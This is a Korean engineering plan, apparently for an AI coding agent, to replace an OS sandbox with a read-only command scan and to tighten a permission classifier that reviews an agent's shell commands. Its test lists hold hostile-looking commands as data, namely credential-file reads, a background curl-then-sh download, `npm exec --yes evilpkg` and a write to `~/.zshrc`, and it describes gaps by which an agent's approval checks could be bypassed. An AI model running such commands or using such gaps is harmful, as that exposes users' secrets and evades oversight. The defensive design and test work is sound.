  - 그 밖의 하위 명령은 false다(`fetch`, `pull`, `config`, `checkout`, `add`, `commit` 등).

표는 코드에서 `satisfies`로 묶은 고정 조회 표로 둔다(메모리의 타입 모델링 규칙). 프로그램을 더하는 일은 표에 줄을
더하는 일이어야 한다.

**이 판정이 보장하지 않는 것**(주석과 decisions.md에 적는다): 저장소의 git 설정이 정한 프로그램(`core.fsmonitor`,
diff driver)은 읽기 git 명령에서도 돈다. 파일 도구는 `.git` 안을 쓰지 못하지만 승인된 명령은 쓸 수 있다.
`PATH`에 있는 이름이 무엇을 가리키는지는 보지 않는다.

### 거절 순서

`run_command`의 handler는 지금처럼 `builtin_overlap`을 먼저 거절한다(스크립트의 모든 단계가 파일 도구로 대체되는
프로그램이면 읽기든 아니든 거절). `network_needs_write`는 지운다.

## 남는 한계 (decisions.md에 적는다. 고치지 않는다)

- 승인되거나 읽기로 판정된 스크립트는 사용자 권한 그대로 돈다. 홈 폴더, 로그인 정보, 네트워크를 OS가 막지 않는다.
- 카드 agent의 스크립트가 사본을 벗어나는 것은 글에 적힌 경로만 잡는다(설계 10). `$`로 만든 경로나 프로그램이
  스스로 고르는 경로로 사용자 폴더를 고치는 것은 막지 못한다. 069의 되돌리기 지점은 채팅 run만 찍는다.
- 스캔은 명령의 글만 본다. `pnpm test`가 부르는 파일을 에이전트가 고쳤을 수 있다.
- 카드의 git 거절(설계 11)은 스크립트에 적힌 `git` 단계만 본다. 프로젝트의 스크립트나 도구가 안에서 부르는 git은
  보지 못한다.
- 순차 모드의 카드(worktree를 쓸 수 없는 프로젝트)는 사용자 폴더에서 바로 돈다(`kanban/worktree.ts`의
  `sequentialWorkspace`). 샌드박스도 되돌리기 지점도 없다(069는 채팅 run만 찍는다). 그 카드의 명령은 사용자
  폴더를 바로 바꾼다. 설계 9는 그 폴더 밖만 본다.
- `looksOnly`는 Windows에서 쓰지 않는다(설계 12). 그곳의 모든 `run_command`는 승인 길로 간다.

## 이 저장소의 규칙 (지킨다)

- AGENTS.md 코드 규칙: `let`/`while`/`throw`/`switch`/`"key" in`/lint-disable/nanoid 금지. Effect v4, typed error,
  분기는 `Match`나 `Option.match`. 포맷팅만 하는 수정 금지.
- 주석은 영어, 쉬운 말. 새 주석에 계획 번호를 쓰지 않는다. decisions.md와 README는 한국어.
- 사용자에게 보이는 문구는 `lint/wording`을 지킨다. 화면 문구를 바꾸면 Lingui 추출을 다시 돌린다(다른 커밋이
  `ko.po`를 어떻게 갱신했는지 `git log -3 -- '**/ko.po'`로 본다).
- 커밋 메시지는 한국어 conventional commit이고 끝에 실행하는 모델의 `Co-Authored-By` 줄을 붙인다.
  `git add -A`, `git commit -a`, `--no-verify` 금지. 자기 경로만 stage한다.
- 테스트는 `--maxWorkers=4`로 돌린다.
- 이미 정식이 된 스킬(`sh-shell`, `run-shell-script`)과 사용자 DB를 건드리지 않는다.

## Worktree 준비 (Step 1 전에 한 번)

```
vp install
vp config
git checkout -- AGENTS.md   # vp config가 고쳐 쓰므로 되돌린다
cp /Users/creejee/etc/context-generactive-agent/packages/turbovec/memory-turbovec.node packages/turbovec/
BASE=$(git rev-parse HEAD)
```

## Steps

### Step 1: 읽기 판정 함수

`packages/memory-agent/src/shell/read-only.ts`에 `looksOnly(script: string): boolean`을 쓴다("읽기 판정 규칙").
`script-text.ts`는 고치지 않는다(다른 세 곳이 그 느슨한 읽기에 기댄다).

`packages/memory-agent/src/shell/read-only.test.ts`:

true여야 하는 것:

```
git status --short
git diff HEAD~1 -- src/a.ts
git log --oneline -20 | head -5
git --no-pager show HEAD:package.json
git branch --show-current
git log --format='%h %s' | grep fix | wc -l
cd packages/memory-agent && git status
node --version
node -v
which pnpm
git ls-files | sort | uniq -c
rg TODO src
grep -n foo src/a.ts
tree src
git status 2>/dev/null
# comment only above\ngit status
```

false여야 하는 것:

```
pnpm test
git status && pnpm test
git checkout main
git branch -D old
git branch new-branch
git tag v1
git fetch
git -c core.pager=less log
git -C /tmp status
git diff --output=x.patch
git grep -Oless foo
git log > log.txt
git log | tee log.txt
git status; rm -rf build
git log --since="$(date)"
git show `git rev-parse HEAD`
FOO=1 git status
./scripts/x.sh --version
node -e 1
sort -o out.txt in.txt
uniq in.txt out.txt
rg --pre cat foo
cat .env
git show HEAD:.env
head -1 config/aws-credentials.json
wc -c < notes.txt
git status &
echo hi > a.txt
date -s 2020-01-01
hostname newname
(빈 문자열)
git log 'unterminated
pnpm why effect
pnpm ls
yarn --version
pnpm --version
tree -o out.txt
sort --compress-program=sh in.txt
tail -n 99 .en?
cat src/*.ts
ls [a]*
rg -uu token ~/.config
rg --hidden token
rg token ~/.config
grep -r token .
cat ../secrets.txt
cat /etc/hosts
git diff --no-index /dev/null ~/.ss?/id_*
```

Windows(설계 12): plan이 `process.platform === "win32"`이면 `git status --short`에도 `AsGiven`을 주는 것을
Step 2의 `tests/run-command.test.ts`에서 본다(플랫폼을 주입할 수 없으면 plan이 받는 `platform` 인자를 더한다).

마지막 `cat .env`류가 false인지는 `isCredentialPath`가 그 낱말에 참인지에 달렸다. 실행자는 `files/paths.ts`의
`isCredentialPath`가 받는 꼴(상대 경로, `HEAD:.env`처럼 앞에 붙은 것)을 읽고, `rev:path` 꼴은 `:` 뒤를 검사한다.

같은 단계에서 `pathsLeaving`(설계 10)도 쓴다. 테스트(`cwd`는 `/w/card`, `roots`는 `/w/card`와 `/tmp`):

나간 경로가 있어야 하는 것:

```
cd ../.. && pnpm test                     → /w
rm -rf ../other
pnpm test --outputFile=/Users/u/out.json
cd src && cp a.ts ../../../x.ts           → /x.ts
cp a.ts ~/a.ts
git -C /Users/u/project commit -m x
```

없어야 하는 것:

```
pnpm test
cd src && cp a.ts ../b.ts                 (/w/card/b.ts)
git diff origin/main..HEAD
curl https://example.com/a/b
pnpm test --outputFile=/tmp/out.json
cmd 2>/dev/null
/usr/bin/env node scripts/x.mjs           (첫 낱말은 프로그램이다)
cd - && rm ../x                           (pwd를 모르므로 상대 경로는 검사하지 않는다)
```

**Verify**:

```
vp run memory-agent#typecheck
cd packages/memory-agent && vp test run --maxWorkers=4 src/shell/read-only.test.ts
```

커밋: `feat(shell): 스크립트가 읽기만 하는지 글로 판정한다`

### Step 2: `run_command`와 sh 스킬이 샌드박스 없이 돈다

2.1 `tools/definitions.ts`: `RunCommandInput`에서 `access`와 `network`를, sh 프로그램에서 `network`를 지운다.
`NetworkHost`는 쓰는 곳이 없어지면 지운다. `runCommandSpec.description`:

```
Run a sh script once on the host, without saving it. A script that only looks (git status, diff, log and show, a tool's version, filters such as head or wc over that output) runs at once without asking. Any other script is approved first, as the permission mode says, so a command you will run again with other arguments belongs in a code skill (save_code_skill, then run_skill), which is approved once. The script runs with the user's own rights and nothing confines it: keep what it changes inside the project. A script made only of what your file tools do (ls, cat, grep, find, rm, …) is refused: call those tools. It returns the output and exit status, or a taskId if still running after yieldMs; retrieve the final result with get_background_result. A running receipt does not prove success.
```

`gatedToolNames`의 주석(260-265)에서 `access "read"`를 "a run_command call that only looks"로 고친다.

2.2 `tools/approved.ts`:

- `run_command`의 plan: `looksOnly(input.script)`이면 `Ungated`. 주석을 사실에 맞게 고친다("A script that only
  looks changes nothing, so no one is asked about it").
- `ScriptRun`에서 `access`를 지운다. `runScript`는 `sandboxPolicy`·`runSandboxed`·`SandboxUnavailable` 갈래 없이
  `runLine(command)`를 돈다.
- `commandRefusal`에서 `network_needs_write`를 지운다.
- 설계 7: `named`가 있고 `!mapsFolder`이면 실패시킨다. `pathWarning` 필드는 `ShellResult`에서 지운다.
- 설계 6: `skills/code-skills.ts`의 저장과 `runnable`에 `runsArguments` 거절을 넣는다. `CodeSkillRejected`의 reason에
  `runs_arguments`를 더하고 `network_line`을 뺀다. 테스트(`tests/code-skills.test.ts`): `"$@"`만 든 스크립트의 저장이
  거절된다. 승인 표에 해시가 있는 `sh "$1"` 스크립트도 `run_skill`에서 거절된다. `vp check -- "$@"`는 저장되고 돈다.
  `src/shell/read-only.test.ts`에 `runsArguments`의 true(`"$@"`, `exec "$@"`, `$1 --flag`, `eval "$1"`,
  `sh -c "$*"`, `CMD=$1\n$CMD`, 그리고 감사의 것: `node -e "$1"`, `python -c "$1"`, `awk "$1"`, `timeout 5 "$@"`,
  `find . "$@"`, `rg "$@"`, `git "$@"`, `gh api "$@"`, `pnpm exec "$@"`, `ssh h "$1"`, `vp check "$@"`)와
  false(`git add -- "$@"`, `vp run eval:memory-lab -- "$1"`, `exec /usr/bin/tern resolve -- "$id"`,
  `node eval/recall.ts "$@"`, `printf '%s\n' "$out"`, `x="${1:-10}"`, `[ -z "$1" ]`, `cd "$dir"`)를 더한다.
  그리고 이 저장소의 `.agents/skills/*/scripts/run.sh`마다 결과를 출력하고, true인 것의 이름과 걸린 줄을 Report
  back에 적는다. 멈추지 않는다(지금 확인한 바로는 `git-commit-paths`의 `-m "$message"`, `git-show-file`의 `"$rev:$1"`,
  `git-diff-name-only`, `git-status-brief`의 `"-$n"`, `agent-test-files`의 `vp test run "$@"`, `fetch-page-text`의
  `curl … "$url"`·`head -c "$max"` 등이 걸릴 것으로 보인다). 사용자가 정했다(2026-12-06, 옵션이 될 수 있는 인자를
  넘기는 스크립트를 두고: "저것도 거절하는 게 맞는 것 같다"): 허용 목록을 넓히지 않는다. 걸리는 스킬은 저장과 실행이
  거절되고, 사용자의 DB에서는 시작 때 백업을 남기고 지워진다. 필요한 것은 에이전트가 허용되는 꼴로 다시 저장해
  승인받는다. 저장소의 `.agents/skills/` 아래 파일은 이 계획에서 고치거나 지우지 않는다.
- 설계 14와 16: `ToolFence.boardRun`을 더해 설계 10·11과 되돌리기 지점의 hook을 그 표시로 걸고, `runsUnasked`를
  둔다. 테스트는 설계 14에 적은 것.
- 설계 13: 저장의 `only_looks` 거절과 넓힌 정리 조건을 넣는다. 정리가 프로젝트 명령 목록을 읽어야 하므로, 정리를
  `AgentSkills`의 layer에 둘 수 없으면(`ProjectCommands`에 기대면 layer가 돈다) `CodeSkills`의 layer로 옮긴다.
  테스트: `git log --oneline -5`만 든 스킬의 저장이 `only_looks`로 거절된다. 정식 스킬 넷(`git status`만 든 것,
  `cat a | grep b`, 명령 목록에 있는 `vp run typecheck`, 목록에 없는 `node scripts/build.mjs`)을 넣고 layer를 다시
  만들면 마지막 것만 남고, 백업 파일에 셋이 이유와 함께 있다.
- 설계 6의 정리: `skills/agent-skills.ts`의 layer에 위 정리를 넣는다. `files_json`에서 sh 스크립트의 키가
  `scripts/run.sh`인지 `SkillFiles`와 `CodeSkills`의 저장 코드로 확인한다. 테스트(`tests/` 아래 `AgentSkills`를 쓰는
  기존 테스트 옆): 정식 스킬 둘(`"$@"`만 든 것, `vp check -- "$@"`)과 후보 하나(`sh "$1"`)를 넣고 layer를 다시 만들면
  `vp check -- "$@"`만 남고 `visible`에도 그것만 보인다. ts 스킬과 `scripts/run.sh`가 없는 스킬은 남는다.
- 설계 10: 카드에서 `looksOnly`가 false인 스크립트는 `pathsLeaving`으로 검사해 나간 경로가 있으면 실패시킨다.
  `tests/code-skills.test.ts`의 카드 사본 케이스 옆에 테스트를 더한다: `cd ../.. && touch x`는 거절되고 아무것도
  만들어지지 않는다. `touch made.txt`는 사본 안에 만든다. `git -C ../.. status`(읽기)는 돈다.
- 설계 11: 같은 카드 run에서 `git` 단계가 `looksOnly`의 git 규칙에 맞지 않으면 실패시킨다. git 규칙을
  `read-only.ts`에서 따로 내보내(`readOnlyGitStep(words)` 같은 이름) 두 곳이 같은 표를 쓴다. 테스트(같은 곳):
  `git commit -am x`, `git branch -D old`, `git branch -f main HEAD~1`, `git reset --hard`, `git checkout -B x`,
  `git push`, `git tag v1`, `git update-ref refs/heads/x HEAD`, `git rebase main`, `git merge x`,
  `pnpm test && git add -A`는 거절되고 저장소의 ref와 HEAD가 그대로다. `git status`, `git diff`는 돈다. 채팅 run의
  `git commit`은 이 거절에 걸리지 않는다(승인 길로 간다).
- `runSkill.description`에서 "runs sandboxed … save the skill again with that host in network"를 지우고
  "A sh skill takes args and runs with the user's own rights."로 둔다.

2.3 `skills/code-skills.ts`: 설계 5. `rewritten`(승인 창에 저장될 꼴을 보이는 것)이 호스트 줄을 더하지 않게 한다.

2.4 테스트:

- `tests/run-command.test.ts`를 다시 쓴다: plan이 `git status --short`에 `Ungated`, `pnpm test`에 `AsGiven`을 준다.
  `{ script: "git status --short", access: "read", network: [] }`처럼 옛 인자가 붙은 호출도 돈다(설계 1).
  읽기 스크립트가 프로젝트 파일을 읽는다. 쓰는 스크립트가 프로젝트를 바꾼다. `builtin_overlap` 거절은 그대로다.
  플랫폼 skip(`skipIf(process.platform !== "darwin")`)을 지운다.
- `tests/code-skills.test.ts`: 호스트 차단, `<sandbox_violations>`, `.agents/skills` 쓰기 거부, 앱 저장소 읽기 거부를
  보던 케이스를 지운다. 승인된 스크립트가 인자와 함께 도는 것, 고쳐진 스크립트가 `not_approved`인 것, 카드 사본의
  경로 바꿔 쓰기는 남긴다. 첫 줄이 `# run_skill network: example.com`인 이미 승인된 스크립트가 그대로 도는 것을
  더한다. 설계 7의 거절을 더한다.
- `tests/agents/background-tasks.test.ts`, `tests/tool-failure.test.ts`, `tests/permission/program-review.test.ts`:
  `access`·`network`·`SandboxUnavailable`에 기대던 곳을 고친다.

**Verify**:

```
vp run memory-agent#typecheck
cd packages/memory-agent && vp test run --maxWorkers=4 tests/run-command.test.ts tests/code-skills.test.ts tests/agents/background-tasks.test.ts tests/tool-failure.test.ts tests/permission
```

커밋: `feat(tools)!: 호스트 명령을 샌드박스 없이 돌리고 읽기만 하는 스크립트는 묻지 않는다`

### Step 3: 검토자

`permissions/classifier.ts`:

- 30행의 sh 프로그램 줄에서 "The script runs in a sandbox … reaches every local service."를 다음으로 바꾼다:
  "Nothing confines the script: it runs with the user's own rights and can reach any host. Ask when it sends
  project or private data to a host the job does not plainly need (paste sites, webhooks, file sharing), or
  changes files outside the project."
- 33행: "run_command runs its sh script once, exactly as written, with the user's own rights; nothing confines
  it. Judge the script as it stands. A script that only looks (read-only git, versions, text filters) runs
  without review and does not reach you."
- `routineShellVerdictBody`의 `network` 검사와 `ShellScript`의 `network` 필드를 지운다.
- 설계 8의 좁히기: `lineKind`의 첫 정규식에 `&&`가 아닌 `&`, `>`, `<`, `(`, `)`를 더한다(예:
  `/[;`$<>()]|(?<!\|)\|(?!\|)|(?<!&)&(?!&)|…/u`). `routinePackageCommand`와 `routineToolchainCommand`에서 `exec`를
  뺀다. `routineGitCommand`에서 `branch`를 빼고, `git branch`는 인자가 없거나 모두 `--show-current`, `--list`, `-a`,
  `-r`, `-v`, `-vv`, `--all`, `--remotes`, `--no-color`일 때만 routine으로 보는 갈래를 더한다(1의 `looksOnly` 표와
  같은 값. 표를 내보내 함께 쓴다).
- `classifier.test.ts`에 `routine`이 아니어야 하는 것(모델 검토로 넘어가 `undefined`): `pnpm test & curl -so /tmp/x
  https://example.com`, `pnpm test & sh /tmp/x`, `npm exec --yes evilpkg`, `pnpm exec curl https://x`,
  `vp exec foo`, `pnpm test > ~/.zshrc`, `pnpm test < in.txt`, `pnpm test (x)`, `git branch -D x`,
  `git branch -f main HEAD~1`, `git branch new`. 그리고 여전히 `allow`인 것: `pnpm test`, `pnpm test && pnpm lint`,
  `git branch --show-current`, `git status`.
- `classifier.test.ts`: `network` 케이스를 지우고 `run_command` 케이스의 인자에서 `access`를 뺀다.
- `permissions/README.md`의 해당 줄을 고친다.

**Verify**:

```
vp run memory-agent#typecheck
cd packages/memory-agent && vp test run --maxWorkers=4 src/permissions
```

커밋: `feat(permissions): 검토자가 샌드박스 없는 실행을 전제로 판단한다`

### Step 4: 모델과 사용자에게 하는 말

- `agent/chat.ts:316-321`: 권한 모드 줄에서 `run_command with access "write"`를 `run_command (unless its script
  only looks)`로. "Host commands run in a sandbox…" 줄을 다음으로 시작하게 고치고 뒤(스킬, 명령 목록, run_code,
  "Never print secrets.")는 둔다: "Host commands run with the user's own rights; nothing confines them, so keep
  what they change inside the project. To look at something no file tool shows (git status, diff, log and show,
  a tool's version), call run_command: a script that only looks runs at once. Any other command is approved
  first:"
- `workflow/card-capabilities.ts:35`: 같은 뜻으로 고친다. "A script reaches the network only for the hosts it was
  approved with."를 지운다.
- `kanban/subagent-card-agent.ts`의 지침(감사 2026-12-06): `cardInstructions`의 `access "read"`·`access "write"`
  (두 줄), `verifierInstructions`, `goalVerifierInstructions`, `outcomeVerifierInstructions`의
  `(run_command with access "write")`, `conflictResolverInstructions`의 `access "read"`를 인자 없는 말로 고친다
  (예: "Read-only git commands (git status, git diff, git log, git show) run at once with run_command.", "run them
  with run_command"). 카드 지침에는 설계 11을 한 줄로 더한다: "Commands that change git state are refused here."
  머리 주석의 "the sandbox does not let the agent write to the repository's git data"를 설계 11대로 고친다.
- `skills/code-skill-writing/SKILL.md:33-34`의 `with access "read" to look …, or with access "write"`를 "a script
  that only looks (git status, diff, log, show) runs without asking"로 고친다.
- (`tools/approved.ts:124`의 `access "write"` 문장은 Step 2가 `network_needs_write`와 함께 지운다.)
- `skills/code-skill-writing/SKILL.md:90-101`: "Network and sandbox for sh scripts" 절을 "What a sh script can
  reach"로 바꾸고 사실대로 쓴다(가두는 것이 없다, 프로젝트 안만 바꾼다, ssh git이 된다). 23행은 코드 샌드박스라 둔다.
- 설계 15: `acp/agent-bridge.ts`의 승인 요청에 스크립트, 안내 문장, 묻는 이유를 싣는다. Verify에
  `tests/agents/acp-bridge.test.ts`를 더해 돌린다.
- `apps/agent/app/entry/chat/approval.tsx`: `ShellSkillNetwork`와 그 쓰임을 지운다. 문구:
  - sh 스킬: "승인하면 이 스크립트는 내용이 바뀌기 전까지 인자만 바꿔 다시 묻지 않고 실행됩니다. 사용자
    권한으로 실행되며, 프로젝트 밖의 파일과 네트워크에도 닿을 수 있습니다."
  - `run_command`: "저장하지 않고 한 번 실행합니다. 사용자 권한으로 실행되며, 프로젝트 밖의 파일과 네트워크에도
    닿을 수 있습니다."
  - 승인 창이 읽는 입력 타입에서 `access`·`network`를 지운다. 옛 대화에 남은 대기 중 승인이 이 타입으로 읽히는지
    확인하고, 읽히지 않으면 두 필드를 선택 필드로 남겨 버린다.
- Lingui 추출을 다시 돌려 `ko.po`를 갱신한다.
- golden: `cd packages/memory-agent && vp test run --maxWorkers=4 tests/model -u`로 갱신한 뒤 diff가 도구 설명과
  system 프롬프트의 위 문장들에만 있는지 본다. 다른 곳이 바뀌었으면 STOP.

**Verify**:

```
vp run memory-agent#typecheck
vp run agent#typecheck
cd packages/memory-agent && vp test run --maxWorkers=4 tests/model tests/golden
vp lint packages/memory-agent/src apps/agent/app/entry/chat/approval.tsx
```

커밋: `feat(agent): 명령 실행에 대한 안내와 승인 창 문구를 샌드박스 없는 실행에 맞춘다`

### Step 5: 샌드박스 코드와 패키지를 지운다

- 지운다: `src/shell/sandbox.ts`, `sandbox-worker.ts`, `sandbox-protocol.ts`, `tests/path-policy.test.ts`의
  `sandboxPolicy` 케이스, `files/path-policy.ts`의 `writableRoots`, `files/paths.ts`의 `credentialNameGlobs`
  (쓰는 곳이 없을 때만. `rg`로 확인한다).
- `packages/memory-agent/package.json`의 export와 의존성, `pnpm-workspace.yaml`의 catalog 줄과 zod 주석의
  "sandbox-runtime keeps its own zod 3", `apps/agent/scripts/package.ts`의 두 곳, `runtime/resources.ts`의 두 곳.
  `vp install`로 lockfile을 갱신한다.
- 남은 언급을 찾는다:
  `rg --hidden -g '!.git' -g '!node_modules' -g '!**/fixtures/**' -g '!docs/**' -g '!plans/**' -i 'sandbox' packages apps`
  `rg --hidden -g '!.git' -g '!node_modules' -g '!**/fixtures/**' -g '!docs/**' -g '!plans/**' -e 'access.{0,3}(read|write)' -e 'network:' packages apps`
  (감사 2026-12-06: `sandbox`만 찾으면 `access "read"`/`"write"`를 말하는 지침과 문서를 놓친다. 두 번째 검색이
  모델에게 가는 글에서 아무것도 찾지 않아야 한다. 코드의 다른 `access`·`network`는 뜻을 보고 둔다.)
  OS 샌드박스를 말하는 주석과 README를 사실대로 고친다(`kanban/card-queue.ts:244`, `kanban/subagent-card-agent.ts:65`,
  `kanban/git-worktrees.ts:116`, `kanban/merge-queue.ts:61`, `files/path-policy.ts:20`·`:409`, `files/paths.ts:346`,
  `shell/README.md`, `tools/README.md`, `runtime/README.md`). 코드 샌드박스(`src/code`, `tools/code.ts`)와
  `ProviderToolSandbox`는 두 낱말이 맞으므로 둔다. 카드의 owner commit과 `--ignore-scripts` 설치의 **동작**은
  바꾸지 않는다. 주석의 이유만 고친다.
- 배포 실행 파일을 빌드해 smoke를 돌린다(`.agents/skills/package-smoke`).

**Verify**:

```
vp run memory-agent#typecheck
vp run agent#typecheck
vp run memory-agent#test:unit
vp run memory-agent#test:feature
rg --hidden -g '!.git' -g '!node_modules' 'sandbox-runtime|runSandboxed|SandboxUnavailable|sandbox_violations' packages apps pnpm-workspace.yaml
```

기대: 마지막 `rg`는 `tests/fixtures`와 golden 대화 기록 밖에서 아무것도 찾지 않는다.

커밋: `refactor(shell)!: OS 샌드박스와 그 런타임 패키지를 지운다`

### Step 6: 결정 기록

- `docs/decisions.md` 맨 끝에 "호스트 명령은 샌드박스 없이 돌리고 스캔으로 가른다 (2026-12-06)": 사용자가 정한 것
  셋, 설계 1–9, 읽기 판정 규칙의 요약과 보장하지 않는 것, 남는 한계, 검토하고 버린 안(네트워크 프록시만 떼고 고정
  규칙을 남기기: 사용자가 보호 대상을 작업 폴더로 정해 버림. 컨테이너·VM: 안이 Linux라 macOS의 툴체인과 맞지
  않음. 채팅을 사본에서 돌리기: 069의 기록을 가리킴).
- 대체하는 결정을 적는다: "셸 스킬 샌드박스 (#22) (2026-10-14)" 전체, "호스트 명령은 접근 수준을 정해
  `run_command`로 실행한다 (2026-11-14)"의 접근 수준과 샌드박스 부분. 두 항목의 머리에 "2026-12-06 대체" 한 줄을
  붙인다(본문은 고치지 않는다).
- `docs/shell-skill-sandbox.md` 맨 위에 "2026-12-06: 이 샌드박스는 걷어냈다. decisions.md의 … 를 본다." 한 줄.

커밋: `docs(decisions): 샌드박스를 걷어내고 명령을 스캔으로 가르는 결정을 적는다`

## 완료 조건

- 위 Verify가 모두 통과한다.
- `vp run -r test`에서 `$BASE`보다 새로 깨진 테스트가 없다.
- `ratchet check --base $BASE --head HEAD`가 exit 0이다.
- package smoke가 통과한다.
- 감사 안전장치(2026-12-06)가 모두 들어갔다: `looksOnly`의 glob·바깥 경로·재귀 인자·`tree -o`·`--compress-program`·
  패키지 관리자 제외, `runsArguments`의 허용 목록, 지운 스킬의 이름 로그와 백업 파일, 빠른 경로의 `&`·`>`·`<`·괄호·
  `exec`·`branch` 좁히기, 카드 run의 git 거절, Windows의 `looksOnly` 끄기. 각각 Step 1–3의 테스트가 있다.
- 두 번째 `rg`(Step 5)가 모델에게 가는 글에서 `access "read"`/`"write"`를 찾지 않는다.

## STOP conditions

- Drift check에 적은 것이 달라졌거나 069가 merge되지 않았다.
- `runsArguments`가 설계 6의 false 목록에 있는 것을 true로 본다(허용 목록이 계획과 다르게 구현됐다). 저장소의 sh
  스킬 여럿이 true인 것은 STOP이 아니다. 사용자가 그것도 거절하기로 정했다. 이름과 줄만 보고한다.
- 남는 인자(`access`, `network`)가 붙은 호출이 스키마에서 거절되고, 스키마를 느슨하게 하지 않고는 풀 수 없다.
- `looksOnly`의 true 목록에 있는 것을 true로 만들려면 "먼저 false" 규칙을 풀어야 한다.
- golden의 diff가 도구 설명과 고친 프롬프트 문장 밖에도 있다.
- 사용자 DB나 이미 정식이 된 스킬을 고쳐야만 테스트가 통과한다.
- package smoke가 샌드박스와 무관한 이유로 `$BASE`에서도 실패한다(보고하고 계속할지 묻는다).

## Report back

- 단계별 commit, STOP에 걸린 것, `$BASE`에서도 깨지던 테스트, 계획과 다르게 한 것과 이유.
- `looksOnly` 표에 계획과 다르게 더하거나 뺀 것.
- 남은 `sandbox` 언급의 목록과 각각 남긴 이유.
